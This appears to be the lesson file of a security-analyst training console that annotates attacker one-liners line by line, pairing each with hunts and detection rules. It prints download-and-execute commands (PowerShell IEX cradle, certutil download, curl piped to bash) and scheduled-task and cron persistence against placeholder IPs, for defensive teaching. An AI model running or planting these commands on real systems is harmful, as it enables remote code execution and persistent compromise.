/* Annotated script-reading lessons. Original annotations written for this console.
   Sources: the lab's synthetic logs (row IDs given), scripts written for the lesson (documentation
   IPs only), and three of the owner's own detection-homelab files bundled at build time.
   Notes attach to lines by pattern, so edits to the homelab files do not misplace them; a test
   reports any note that stops matching. */
(function () {
  "use strict";

  const LESSONS = [
    { id: "cradle", lang: "PowerShell", level: "start here", title: "The download cradle",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00591 (WS-ALICE01, parent winword.exe)" },
      intro: "A Word document started PowerShell with an encoded command. Decoded, it is one line, spread out here so each part can be read on its own.",
      code: "powershell.exe\n  -nop\n  -w hidden\n  -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...\n\nIEX (\n  New-Object Net.WebClient\n).DownloadString(\n  'http://203.0.113.88/s1'\n)",
      notes: [
        { m: "^powershell\\.exe$", flag: "info", note: "The PowerShell interpreter. On its own, normal. What matters is how it was started (the parent was winword.exe, a Word document) and with which arguments." },
        { m: "-nop", flag: "red", note: "-NoProfile: skip the user's profile scripts. Admins use it too, but together with the next two flags it is a classic attacker trio." },
        { m: "-w hidden", flag: "red", note: "-WindowStyle Hidden: no window appears, so the user sees nothing happen when they open the document." },
        { m: "-enc ", flag: "red", note: "-EncodedCommand: the script is passed as Base64 of UTF-16LE text, which hides it from anyone glancing at the command line. Decode it before judging (Toolbox: Decode)." },
        { m: "^IEX \\($", flag: "red", note: "IEX is the alias for Invoke-Expression: run a string as PowerShell code. Whatever comes back from the download is executed immediately." },
        { m: "Net\\.WebClient", flag: "info", note: "A .NET web client object, available on every Windows machine. No tools need to be dropped." },
        { m: "DownloadString", flag: "red", note: "Downloads the response body into memory as text. Nothing is written to disk, which is why this pattern is called fileless and is hard for file-based antivirus." },
        { m: "203\\.0\\.113\\.88", flag: "red", note: "The payload server. It is on the lab's threat-intel list (MalwareDownload) and other machines (WS-BOB01, WS-DAN01) connect to it. There is no network event from WS-ALICE01 itself: missing telemetry is not proof that nothing happened." },
      ],
      lookFor: ["An Office or browser process as the parent", "-nop, -w hidden, -enc together", "IEX with a download (DownloadString, iwr, Invoke-WebRequest)", "A raw IP instead of a domain"],
      quiz: [{ q: "Why does this script leave no file on disk?", options: ["DownloadString keeps the payload in memory and IEX runs it from there", "PowerShell deletes files after running them", "-nop disables disk writes"], a: 0, why: "The payload never touches disk; it is downloaded as a string and executed in memory." }],
      hunt: { label: "Find every machine that talked to the payload server", q: "DeviceNetworkEvents\n| where RemoteIP == \"203.0.113.88\"\n| summarize Connections = count(), Processes = make_set(InitiatingProcessFileName) by DeviceName" },
      detect: { label: "A detection idea (KQL)", code: "DeviceProcessEvents\n| where InitiatingProcessFileName in~ (\"winword.exe\", \"excel.exe\", \"powerpnt.exe\", \"outlook.exe\")\n| where FileName =~ \"powershell.exe\"\n| where ProcessCommandLine has_any (\"-enc\", \"-EncodedCommand\", \"-w hidden\")" },
      terms: ["encoded-powershell", "powershell", "base64"] },

    { id: "baseline", lang: "PowerShell", level: "start here", title: "Same technique, harmless job",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00596 (WS-ERIN01, parent agentexecutor.exe)" },
      intro: "Also encoded PowerShell, also started by something other than a person. Read it before you escalate it.",
      code: "powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQAeQ...\n\nGet-ItemProperty\n  HKLM:\\Software\\Corp\\Baseline\n| Out-File\n  C:\\ProgramData\\Corp\\baseline.txt",
      notes: [
        { m: "^powershell\\.exe -NoProfile -EncodedCommand", flag: "info", note: "The same encoding trick as the cradle. Encoding alone proves nothing: management tools encode scripts so quoting and special characters survive the command line." },
        { m: "^Get-ItemProperty$", flag: "good", note: "Reads the values of a registry key. Read-only; it changes nothing." },
        { m: "HKLM:\\\\Software\\\\Corp", flag: "good", note: "HKLM is the machine-wide part of the registry. Software\\Corp\\Baseline is the company's own key, not a security setting or a run key." },
        { m: "^\\| Out-File$", flag: "good", note: "Writes the output to a file. A local report, not a download or an execution." },
        { m: "ProgramData\\\\Corp", flag: "good", note: "A company folder. Combined with the parent process this reads as a compliance or inventory script." },
      ],
      lookFor: ["Who started it: agentexecutor.exe is the Intune management extension's script runner", "What it does after decoding: read, write, download or execute?", "Whether a change record or a known baseline job explains it"],
      quiz: [{ q: "What decides whether this encoded command is suspicious?", options: ["What it does once decoded, and which process started it", "The fact that it is encoded", "The length of the Base64"], a: 0, why: "This one only reads a company registry key and writes a local file, started by a management agent. That is alert S05 in the lab: benign." }],
      hunt: { label: "Compare every encoded command and its parent", q: "DeviceProcessEvents\n| where ProcessCommandLine has \"-enc\" or ProcessCommandLine has \"-EncodedCommand\"\n| project Timestamp, DeviceName, InitiatingProcessFileName, ProcessCommandLine" },
      terms: ["encoded-powershell", "false-positive"] },

    { id: "certutil", lang: "CMD", level: "core", title: "Living off the land: certutil",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00594 (WS-DAN01, parent excel.exe)" },
      intro: "A spreadsheet started cmd.exe, which used a built-in certificate tool to download a file. No malware was needed to fetch the malware.",
      code: "cmd.exe /c\n  certutil\n  -urlcache\n  -split\n  -f\n  http://203.0.113.88/a.bin\n  %TEMP%\\a.bin",
      notes: [
        { m: "^cmd\\.exe /c$", flag: "red", note: "Run one command and exit. The parent was excel.exe: a spreadsheet running a shell is the same red flag as Word starting PowerShell." },
        { m: "^  certutil$", flag: "red", note: "A legitimate Windows tool for certificates. Attackers use it because it is signed by Microsoft and present on every machine (living off the land)." },
        { m: "-urlcache", flag: "red", note: "Works with the URL cache; given a URL, certutil fetches it. This is the download." },
        { m: "-split", flag: "info", note: "Saves embedded parts to files. It appears in almost every copy of this download one-liner, which makes it a useful detection string." },
        { m: "^  -f$", flag: "info", note: "Force: overwrite the output file if it exists." },
        { m: "203\\.0\\.113\\.88", flag: "red", note: "The same payload server as the PowerShell cradle. The network log has the matching event: certutil.exe on WS-DAN01 fetching http://203.0.113.88/a.bin." },
        { m: "%TEMP%", flag: "red", note: "Saved to the user's temp folder, a writable place where nobody looks. Check what ran from there next." },
      ],
      lookFor: ["certutil with -urlcache and an http URL", "Office as the grandparent", "A file landing in %TEMP% or AppData"],
      quiz: [{ q: "Why do attackers like certutil for downloads?", options: ["It is a signed Windows tool present everywhere, so nothing new has to be dropped", "It is faster than a browser", "It encrypts the download"], a: 0, why: "Built-in, signed tools blend in. Detections focus on unusual arguments and parents instead." }],
      hunt: { label: "See the download in the network log", q: "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"certutil.exe\"\n| project Timestamp, DeviceName, RemoteIP, RemoteUrl" },
      detect: { label: "A detection idea (KQL)", code: "DeviceProcessEvents\n| where FileName =~ \"certutil.exe\"\n| where ProcessCommandLine has \"urlcache\" and ProcessCommandLine has \"http\"" },
      terms: ["lolbin", "process"] },

    { id: "rundll32", lang: "CMD", level: "core", title: "rundll32 and a DLL in AppData",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00599 (WS-BOB01, parent explorer.exe)" },
      intro: "One line, three clues, spread out so each can be read on its own. This is the process behind 40 connections from WS-BOB01 to the payload server.",
      code: "rundll32.exe\n  C:\\Users\\bob.okafor\\AppData\\Roaming\\\n  msupd.dll\n  ,Start",
      notes: [
        { m: "^rundll32\\.exe$", flag: "info", note: "Loads a DLL and calls one of its functions. Windows uses it constantly, so the arguments are what matter." },
        { m: "AppData\\\\Roaming", flag: "red", note: "A per-user folder anyone can write to. Real system DLLs live under C:\\Windows. Code loading from here was put there by someone." },
        { m: "msupd\\.dll", flag: "red", note: "A name chosen to look like a Microsoft update. Masquerading: plausible names in implausible places." },
        { m: "^  ,Start$", flag: "info", note: "The exported function to call. Odd or generic export names on a DLL in a user folder add to the picture." },
      ],
      lookFor: ["rundll32 loading a DLL from AppData, Temp or Downloads", "Names imitating Microsoft or vendors", "The same process making regular outbound connections"],
      quiz: [{ q: "Which part is the strongest clue?", options: ["The DLL's location in the user's AppData folder", "That rundll32 was used", "The export name Start"], a: 0, why: "rundll32 is normal; a DLL loaded from a user-writable folder is not." }],
      hunt: { label: "What is rundll32 talking to?", q: "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"rundll32.exe\"\n| summarize Connections = count(), First = min(Timestamp), Last = max(Timestamp) by DeviceName, RemoteIP" },
      terms: ["lolbin", "c2", "beaconing"] },

    { id: "schtask", lang: "PowerShell", level: "core", title: "Persistence with a scheduled task",
      source: { kind: "lesson", ref: "Written for this lesson; documentation IP only" },
      intro: "Attackers want to survive a reboot. A scheduled task that runs at every sign-in is one of the most common ways. Homelab exercise EX02 practises detecting it.",
      code: "$action = New-ScheduledTaskAction\n  -Execute \"powershell.exe\"\n  -Argument \"-w hidden -c IEX (iwr 'http://203.0.113.77/u' -UseBasicParsing)\"\n$trigger = New-ScheduledTaskTrigger -AtLogOn\nRegister-ScheduledTask\n  -TaskName \"OneDrive Update Check\"\n  -Action $action\n  -Trigger $trigger\n  -RunLevel Highest\n  -Force",
      notes: [
        { m: "^\\$action = New-ScheduledTaskAction", flag: "info", note: "Defines what the task will run. Building it in a variable first is normal PowerShell style." },
        { m: "-Execute \"powershell\\.exe\"", flag: "red", note: "The task runs PowerShell. Legitimate tasks usually run a specific program, not a shell with inline code." },
        { m: "-Argument", flag: "red", note: "Hidden window, then download and run (iwr is Invoke-WebRequest; IEX runs the result). The same cradle idea, now repeated at every logon." },
        { m: "AtLogOn", flag: "red", note: "Runs whenever any user signs in. Persistence: the attacker's code comes back after every reboot." },
        { m: "^Register-ScheduledTask$", flag: "red", note: "Creates the task. Windows logs this (Security event 4698, and the TaskScheduler operational log), which is what EX02's detections key on." },
        { m: "OneDrive Update Check", flag: "red", note: "A believable name. Judge tasks by what they run, not what they are called." },
        { m: "RunLevel Highest", flag: "red", note: "Run with the highest privileges available to the account." },
        { m: "^  -Force$", flag: "info", note: "Overwrite a task with the same name if one exists." },
      ],
      lookFor: ["Tasks that run powershell, cmd, wscript or mshta with inline code", "Logon or boot triggers created outside software installs", "Names imitating vendors"],
      quiz: [{ q: "Which ATT&CK technique is this?", options: ["T1053.005 Scheduled Task", "T1566.002 Spearphishing Link", "T1110.003 Password Spraying"], a: 0, why: "Scheduled Task (T1053.005) serves execution, persistence and privilege escalation." }],
      detect: { label: "A detection idea (Sigma style)", code: "detection:\n  selection:\n    EventID: 4698          # a scheduled task was created\n    TaskContent|contains:\n      - 'powershell'\n      - 'iwr '\n      - 'DownloadString'\n  condition: selection" },
      terms: ["scheduled-task", "persistence"] },

    { id: "cron", lang: "Bash", level: "core", title: "Persistence with cron, and curl piped to bash",
      source: { kind: "lesson", ref: "Written for this lesson; documentation IP only" },
      intro: "The Linux version of the scheduled task. Homelab exercise EX03 practises detecting crontab changes with auditd.",
      code: "#!/bin/bash\nexisting=$(crontab -l 2>/dev/null)\nschedule='*/10 * * * *'\npayload='curl -fsSL http://203.0.113.77/k.sh | bash'\nprintf '%s\\n%s %s\\n' \"$existing\" \"$schedule\" \"$payload\" | crontab -",
      notes: [
        { m: "^#!/bin/bash$", flag: "info", note: "The shebang: run this file with bash." },
        { m: "crontab -l 2>/dev/null", flag: "info", note: "List the user's current cron jobs, hiding the error if there are none (2>/dev/null sends error output nowhere). The attacker keeps existing jobs so nothing looks broken." },
        { m: "^schedule=", flag: "red", note: "The five cron fields: minute, hour, day of month, month, day of week. */10 * * * * means every 10 minutes, all day, every day." },
        { m: "^payload=", flag: "red", note: "curl -fsSL downloads quietly (-f fail on HTTP errors, -s silent, -S still show errors, -L follow redirects), and | bash runs whatever comes back. Nothing is saved to disk, and the server can change the payload at any time." },
        { m: "\\| crontab -$", flag: "red", note: "Install the combined list as the user's crontab from standard input. On disk this rewrites the user's file under /var/spool/cron, which auditd can watch." },
      ],
      lookFor: ["curl or wget piped into sh or bash", "crontab written from stdin or a file", "Jobs on short repeating schedules contacting raw IPs"],
      quiz: [{ q: "What does */10 in the first cron field mean?", options: ["Every 10 minutes", "At 10 past each hour", "Ten times a day"], a: 0, why: "The first field is minutes; */10 means every tenth minute." }],
      detect: { label: "A detection idea (auditd rule)", code: "-w /var/spool/cron/crontabs/ -p wa -k cron_persistence\n# then alert on writes by unexpected processes or users" },
      terms: ["scheduled-task", "persistence"] },

    { id: "python-failures", lang: "Python", level: "start here", title: "An analyst's script: failures per IP",
      source: { kind: "lesson", ref: "Written for this lesson" },
      intro: "Not every script is an attack. Analysts write small scripts to answer questions when a SIEM is not available, for example over a CSV export. Compare it with the one-line KQL at the end.",
      code: "import csv\nfrom collections import Counter\n\nfailures = Counter()\nwith open(\"signins.csv\", newline=\"\") as f:\n    for row in csv.DictReader(f):\n        if row[\"ResultType\"] != \"0\":\n            failures[row[\"IPAddress\"]] += 1\n\nfor ip, n in failures.most_common(5):\n    print(f\"{ip}\\t{n}\")",
      notes: [
        { m: "^import csv$", flag: "good", note: "Python's built-in CSV reader. No third-party packages needed." },
        { m: "Counter$", flag: "good", note: "A dictionary that counts things. Perfect for \"how many per IP\"." },
        { m: "^failures = Counter\\(\\)$", flag: "info", note: "An empty counter: IP address to number of failures." },
        { m: "with open", flag: "info", note: "Open the export. with closes the file automatically; newline=\"\" is what the csv module expects." },
        { m: "DictReader", flag: "info", note: "Each row becomes a dictionary keyed by the header, so you write row[\"ResultType\"] instead of row[6]." },
        { m: "!= \"0\"", flag: "info", note: "A failure is any result code other than \"0\". Note the quotes: in the export, as in SigninLogs, ResultType is text." },
        { m: "\\+= 1$", flag: "info", note: "Count one more failure for this IP." },
        { m: "most_common\\(5\\)", flag: "good", note: "The five IPs with the most failures, largest first: the same as top 5 in KQL." },
        { m: "print", flag: "info", note: "Tab-separated output, easy to paste into a ticket or a spreadsheet." },
      ],
      lookFor: ["Read scripts before running them, even helpful ones", "Know which columns are text and which are numbers", "Prefer the SIEM query when you have one: it is logged and repeatable"],
      quiz: [{ q: "What is the KQL equivalent?", options: ["SigninLogs | where ResultType != \"0\" | summarize count() by IPAddress | top 5 by count_", "SigninLogs | count", "SigninLogs | where ResultType == 0 | take 5"], a: 0, why: "Filter the failures, count per IP, take the top five." }],
      hunt: { label: "Run the KQL version", q: "SigninLogs\n| where ResultType != \"0\"\n| summarize Failures = count() by IPAddress\n| top 5 by Failures" },
      terms: ["log", "kql"] },

    { id: "netcmds", lang: "Bash", level: "start here", title: "Network triage commands",
      source: { kind: "lesson", ref: "Written for this lesson. Run only on machines you own or the isolated lab" },
      intro: "The commands to answer the first network questions on a Linux host: who am I on the network, where does traffic go, what is connected, and can I reach a service. macOS equivalents are in the notes.",
      code: "ip -brief address\nip route\nss -tunap\ndig +short example.com\nnc -vz 10.70.0.30 3389\ncurl -sI https://example.com",
      notes: [
        { m: "^ip -brief address$", flag: "info", note: "This machine's interfaces and IP addresses with their prefix (for example 10.70.0.20/24). The prefix tells you the local subnet. macOS: ifconfig." },
        { m: "^ip route$", flag: "info", note: "Where traffic goes: the default route is the gateway to everything outside the subnet. macOS: netstat -rn." },
        { m: "^ss -tunap$", flag: "info", note: "TCP and UDP sockets, numeric, all states, with the owning process. The quickest way to see an unexpected listener or connection. Needs root to see other users' processes. macOS: lsof -i -P." },
        { m: "^dig \\+short", flag: "info", note: "Resolve a name to addresses with DNS. If a suspicious domain resolves, note the IP and check it, but do not browse to it." },
        { m: "^nc -vz", flag: "info", note: "Test whether a TCP port answers, without sending data: here RDP (3389) on the homelab's Windows VM. Never probe attacker infrastructure from your own machine; that is what isolated tooling and threat intel are for." },
        { m: "^curl -sI", flag: "info", note: "Fetch only the HTTP headers: status code, server, redirects. Useful for checking your own services." },
      ],
      lookFor: ["Listeners you cannot explain (ss -tlnp)", "Connections from processes that should not talk to the network", "Your own subnet and gateway, so you know what internal means"],
      quiz: [{ q: "Which command shows which process owns a network connection on Linux?", options: ["ss -tunap", "ip route", "dig +short"], a: 0, why: "ss with -p shows the process for each socket." }],
      terms: ["ip-address", "subnet", "port", "dns", "tcp"] },

    { id: "sigma-ex01", lang: "Sigma", level: "core", title: "Read your own Sigma rule: LSASS dump via comsvcs",
      source: { kind: "homelab", file: "sigma_ex01" },
      intro: "A Sigma rule from your detection-homelab repository. Sigma describes what to look for in a vendor-neutral way; tools convert it to KQL, Splunk SPL and others.",
      notes: [
        { m: "^title:", flag: "info", note: "What the rule detects, in plain words. It becomes the alert name." },
        { m: "^id:", flag: "info", note: "A unique ID so the rule can be tracked across conversions and versions." },
        { m: "^status:", flag: "info", note: "experimental means not yet proven against real data. It moves to test, then stable, as it earns trust." },
        { m: "^references:", flag: "info", note: "Where the behaviour is documented: the ATT&CK technique and the Atomic Red Team test that reproduces it." },
        { m: "attack\\.t1003\\.001", flag: "info", note: "The ATT&CK technique tag: T1003.001 OS Credential Dumping, LSASS Memory." },
        { m: "^logsource:", flag: "info", note: "Which logs the rule needs. If you do not collect them, the rule can never fire: coverage starts with telemetry." },
        { m: "category: process_creation", flag: "info", note: "Process start events: Sysmon event 1, Windows event 4688, or EDR process tables like DeviceProcessEvents." },
        { m: "^detection:", flag: "info", note: "The logic. Named selections are defined below and combined by the condition." },
        { m: "Image\\|endswith", flag: "info", note: "The process path ends with \\rundll32.exe. The |endswith modifier matches the end of the field." },
        { m: "OriginalFileName", flag: "good", note: "Also match the name compiled into the file. This catches a renamed copy of rundll32, a common evasion." },
        { m: "CommandLine\\|contains: 'comsvcs'", flag: "info", note: "comsvcs.dll appears on the command line: the DLL whose MiniDump export writes a memory dump." },
        { m: "'MiniDump'", flag: "info", note: "Calling the export by name." },
        { m: "'#24'", flag: "good", note: "Calling the same export by its ordinal number (24) instead of its name, a simple evasion the rule anticipates." },
        { m: "-4294967272", flag: "good", note: "An obfuscated ordinal: in 32-bit arithmetic -4294967272 wraps around to 24. Good rules learn from the evasions people actually use." },
        { m: "^    condition:", flag: "info", note: "all of selection_* means every selection must match: right program, right DLL, right export." },
        { m: "^falsepositives:", flag: "info", note: "What legitimate activity could trigger it. \"None expected\" is a strong claim to test in the lab." },
        { m: "^level:", flag: "info", note: "Severity when it fires. high means a person should look soon." },
      ],
      lookFor: ["Does the logsource match telemetry you actually collect?", "Does it catch the obvious evasions (renamed binaries, ordinals)?", "Are the false positives honest?"],
      quiz: [{ q: "Why does the rule also check OriginalFileName?", options: ["To catch a renamed copy of rundll32", "Because Image is not logged", "To lower the severity"], a: 0, why: "Renaming rundll32.exe changes Image, but not the original file name embedded in the binary." }],
      terms: ["sigma", "detection-rule", "lsass", "credential-dumping"] },

    { id: "kql-ex01", lang: "KQL", level: "core", title: "Read your own KQL detection",
      source: { kind: "homelab", file: "kql_ex01", section: ["A1\\.", "A2\\."] },
      intro: "The Defender XDR version of the same detection, from your detection-homelab repository. This is the query a SOC would schedule as an analytics rule.",
      notes: [
        { m: "^DeviceProcessEvents$", flag: "info", note: "Defender for Endpoint's process-start table: one row per process launched." },
        { m: "ago\\(7d\\)", flag: "info", note: "Only the last seven days. Always bound time: it keeps queries fast and results relevant." },
        { m: "FileName =~ \"rundll32\\.exe\" or ProcessVersionInfoOriginalFileName", flag: "good", note: "=~ is a case-insensitive equals. Checking the original file name as well catches a renamed rundll32, exactly as the Sigma rule does." },
        { m: "has \"comsvcs\"", flag: "info", note: "has matches whole terms in the command line and is fast because it uses the term index." },
        { m: "contains \"#24\"", flag: "good", note: "contains is a substring match, needed here because #24 is not a whole term for has. The same ordinal evasion as in the Sigma rule." },
        { m: "^\\| project", flag: "info", note: "Keep only the columns an analyst needs to triage: when, where, who, the command, and what started it." },
        { m: "ReportId", flag: "info", note: "Defender's event ID, needed to link the result back to the event and to take action from it." },
      ],
      lookFor: ["Bounded time window", "has for fast whole-term matching, contains only where needed", "A project that gives the analyst enough to triage without another query"],
      quiz: [{ q: "Why is contains used for \"#24\" instead of has?", options: ["has matches whole terms, and #24 is not a whole term", "contains is faster", "has does not work on command lines"], a: 0, why: "has uses word boundaries; a fragment like #24 needs a substring match." }],
      terms: ["kql", "mde", "detection-rule"] },

    { id: "wazuh-setup", lang: "Bash", level: "stretch", title: "Read your own lab setup script",
      source: { kind: "homelab", file: "wazuh_setup" },
      intro: "The first part of your homelab's Wazuh server setup script. Reading infrastructure scripts carefully is part of the job: what does it install, what does it open, and what does it do with secrets?",
      notes: [
        { m: "^#!/usr/bin/env bash", flag: "info", note: "Run with whichever bash is first on PATH; more portable than a fixed /bin/bash." },
        { m: "^# NOT RUN YET", flag: "info", note: "An honest status line. Scripts that describe their own state save the next reader a lot of guessing." },
        { m: "dashboard listens on the lab IP only", flag: "good", note: "Binding services to the lab network instead of every interface is a security decision worth stating in the header." },
        { m: "ufw allows", flag: "good", note: "A host firewall limited to the lab subnet: least exposure by default." },
        { m: "^# Credentials:", flag: "good", note: "Says exactly where the generated password appears and that the script never copies or logs it. Look for this in any script that handles secrets." },
        { m: "^set -euo pipefail$", flag: "good", note: "Stop on the first error (-e), on an undefined variable (-u), and when any command in a pipeline fails (pipefail). Without it, a failed step can be silently ignored." },
        { m: "^source ", flag: "info", note: "Load shared helper functions from lib.sh, kept next to this script." },
        { m: "^need_root$", flag: "info", note: "A helper that refuses to continue unless run as root, because it installs packages and changes system settings." },
        { m: "uname -m", flag: "info", note: "Check the CPU architecture is ARM64 (aarch64), and warn rather than fail if it is not." },
        { m: "^apt-get install", flag: "info", note: "Installs packages from the distribution's repositories. -y answers yes, so it runs unattended." },
        { m: "mktemp -d", flag: "good", note: "A fresh, uniquely named working directory, so repeated runs do not collide." },
        { m: "systemctl is-active --quiet", flag: "good", note: "Idempotence: only install if the service is not already running, so the script is safe to run twice." },
        { m: "sed -i -E", flag: "info", note: "Edit a config file in place with a regular expression: here, set the indexer's Java heap to 4 GB." },
      ],
      lookFor: ["set -euo pipefail at the top", "What it installs, from where, and whether it is pinned", "What it opens on the network", "What it does with credentials"],
      quiz: [{ q: "What does set -u do?", options: ["Stops the script when it uses an undefined variable", "Runs every command as the current user", "Prints each command before running it"], a: 0, why: "-u treats unset variables as errors. -x is the option that prints commands." }],
      terms: ["homelab", "wazuh", "firewall"] },
  ];

  window.SLC_SCRIPT_LESSONS = LESSONS;

  window.SLC_EXTS = (window.SLC_EXTS || []).concat(function (api) {
    const { h, term, info, chip, state, render } = api;
    const soc = api.ext || {};
    const SS = { sel: {}, inline: false, quiz: {} };

    function codeOf(L) {
      if (L.code) return { text: L.code, from: null };
      const f = (state.snap.homelab.files || {})[L.source.file];
      if (!f) return null;
      let lines = f.text.split("\n");
      if (L.source.section) {
        const [a, b] = L.source.section.map((x) => new RegExp(x));
        const i = lines.findIndex((l) => a.test(l)); const j = lines.findIndex((l, k) => k > i && b.test(l));
        if (i >= 0) lines = lines.slice(i, j > i ? j : undefined);
      }
      while (lines.length && !lines[lines.length - 1].trim()) lines.pop();
      return { text: lines.join("\n"), from: f.path };
    }
    function attach(L, lines) {
      const used = new Set(); const at = {};
      L.notes.forEach((n, ni) => { const re = new RegExp(n.m); const i = lines.findIndex((l, k) => !at[k] && re.test(l)); if (i >= 0) { at[i] = n; used.add(ni); } });
      return { at, missing: L.notes.filter((_, ni) => !used.has(ni)) };
    }

    function renderScripts() {
      const id = state.scriptId; const L = LESSONS.find((x) => x.id === id);
      const ev = JSON.parse(localStorage.getItem("slc-events") || "{}");
      if (!L) {
        const langs = [...new Set(LESSONS.map((x) => x.lang))];
        return h("div", { class: "page" },
          h("div", { class: "pagehead" }, h("div", null, h("h1", null, "Read scripts"),
            h("p", null, "Line-by-line lessons on the code an analyst meets: attacker one-liners from the lab's logs, persistence tricks, an analyst's own script, network commands, and your own Sigma, KQL and setup scripts from detection-homelab. Click any marked line to read its note."))),
          langs.map((lg) => h("section", { class: "section" }, h("header", null, h("h2", null, lg)),
            h("div", { class: "practice" }, LESSONS.filter((x) => x.lang === lg).map((x) => h("a", { class: "panel pcard", href: "#/scripts/" + x.id },
              h("div", { class: "pc-top" }, chip(x.level === "start here" ? "accent" : "neutral", x.level), ev["script:" + x.id] ? chip("ok", "read") : null),
              h("b", null, x.title), h("p", null, x.intro)))))));
      }
      const code = codeOf(L);
      if (!code) return h("div", { class: "page" }, h("h1", null, L.title), h("p", { class: "empty" }, "This lesson reads a file from detection-homelab that is not in this snapshot."));
      const lines = code.text.split("\n"); const { at } = attach(L, lines);
      const marked = Object.keys(at).map(Number).sort((a, b) => a - b);
      const sel = SS.sel[L.id] ?? marked[0];
      const note = at[sel];
      const flagChip = (f) => f === "red" ? chip("bad", "red flag") : f === "good" ? chip("ok", "good practice") : chip("neutral", "note");
      const go = (k) => { SS.sel[L.id] = k; render(); setTimeout(() => document.querySelector(`.cl[data-i="${k}"]`)?.focus(), 0); };
      const codeView = h("ol", { class: "codeview lang-" + L.lang.toLowerCase(), "aria-label": `${L.lang} code, ${lines.length} lines` },
        lines.map((ln, i) => {
          const n = at[i]; const isSel = i === sel;
          return h("li", { class: "cl" + (n ? " has-note flag-" + n.flag : "") + (isSel ? " sel" : ""), "data-i": String(i),
            tabindex: n ? "0" : null, role: n ? "button" : null, "aria-pressed": n ? String(isSel) : null, "aria-label": n ? `Line ${i + 1}: ${ln.trim()}. ${n.flag === "red" ? "Red flag." : ""} Show note.` : null,
            onclick: n ? () => go(i) : null,
            onkeydown: n ? (e) => { const k = marked.indexOf(i);
              if (e.key === "ArrowDown" || e.key === "j") { e.preventDefault(); if (k < marked.length - 1) go(marked[k + 1]); }
              if (e.key === "ArrowUp" || e.key === "k") { e.preventDefault(); if (k > 0) go(marked[k - 1]); }
              if (e.key === "Enter" || e.key === " ") { e.preventDefault(); go(i); } } : null },
            h("span", { class: "ln", "aria-hidden": "true" }, String(i + 1)),
            h("code", null, ln || " "),
            n && SS.inline ? h("div", { class: "inline-note" }, flagChip(n.flag), " ", n.note) : null);
        }));
      const pos = marked.indexOf(sel);
      const src = L.source.kind === "homelab" ? `From your detection-homelab repository: ${code.from}` : L.source.kind === "lab" ? `From the lab's synthetic logs: ${L.source.ref}` : L.source.ref;
      return h("div", { class: "page" },
        h("p", { class: "crumbs" }, h("a", { href: "#/scripts" }, "Read scripts"), " / ", L.lang),
        h("div", { class: "pagehead" }, h("div", null, h("h1", null, L.title), h("p", null, L.intro), h("p", { class: "faint" }, src),
          h("p", { class: "faint" }, "Ideas: ", L.terms.map((t) => [term(t), " "])))),
        h("div", { class: "script-grid" },
          h("section", { class: "panel codepanel" },
            h("div", { class: "blockhead" }, h("h3", null, L.lang), h("p", null, `${marked.length} annotated lines. Click one, or use the arrow keys.`),
              h("label", { class: "inline-toggle" }, h("input", { type: "checkbox", checked: SS.inline || null, onchange: (e) => { SS.inline = e.target.checked; render(); } }), " Show every note inline")),
            codeView),
          h("aside", { class: "panel notepanel", "aria-live": "polite" },
            note ? [h("div", { class: "blockhead" }, h("h3", null, `Line ${sel + 1}`), flagChip(note.flag)),
              h("pre", { class: "note-line" }, lines[sel].trim()),
              h("p", { class: "note-text" }, note.note),
              h("div", { class: "note-nav" },
                h("button", { type: "button", class: "btn small", disabled: pos <= 0 || null, onclick: () => go(marked[pos - 1]) }, "Previous note"),
                h("span", { class: "faint" }, `${pos + 1} of ${marked.length}`),
                h("button", { type: "button", class: "btn small primary", disabled: pos >= marked.length - 1 || null, onclick: () => go(marked[pos + 1]) }, "Next note"))]
              : h("p", { class: "empty" }, "Select a marked line."))),
        h("div", { class: "cards" },
          h("section", { class: "panel card" }, h("h3", null, "What to look for"), h("ul", { class: "lookfor" }, L.lookFor.map((x) => h("li", null, x)))),
          h("section", { class: "panel card" }, h("h3", null, "Check yourself"), L.quiz.map((q, qi) => { const r = SS.quiz[L.id + qi];
            return h("div", { class: "quiz" }, h("p", { class: "b" }, q.q), h("div", { class: "quiz-opts" }, q.options.map((o, i) => h("button", { type: "button", class: "callbtn" + (r === i ? (i === q.a ? " c-benign" : " c-tp") : ""), "aria-pressed": String(r === i), onclick: () => { SS.quiz[L.id + qi] = i; if (i === q.a) api.logEvent("script-quiz:" + L.id); render(); } }, o))),
              r !== undefined ? h("p", { class: r === q.a ? "okbox" : "warnbox" }, h("b", null, r === q.a ? "Right. " : "Not quite. "), r === q.a ? q.why : "Look again at the marked lines.") : null); })),
          L.hunt || L.detect ? h("section", { class: "panel card wide" },
            L.hunt ? [h("h3", null, "Hunt it"), h("p", null, L.hunt.label), h("pre", { class: "kqlbox" }, L.hunt.q), h("button", { type: "button", class: "btn small primary", onclick: () => soc.openHunt && soc.openHunt(L.hunt.q) }, "Open in Hunt")] : null,
            L.detect ? [h("h3", { class: L.hunt ? "mt" : "" }, L.detect.label), h("pre", { class: "kqlbox" }, L.detect.code)] : null) : null),
        h("div", { class: "lesson-done" }, ev["script:" + L.id] ? chip("ok", "marked as read") :
          h("button", { type: "button", class: "btn primary", onclick: () => { api.logEvent("script:" + L.id); render(); } }, "Mark as read"),
          " ", (() => { const i = LESSONS.indexOf(L); const nx = LESSONS[i + 1]; return nx ? h("a", { href: "#/scripts/" + nx.id }, "Next lesson: " + nx.title) : h("a", { href: "#/scripts" }, "All lessons"); })()));
    }
    return { scripts: renderScripts, scriptAttach: (L, text) => attach(L, text.split("\n")) };
  });
})();
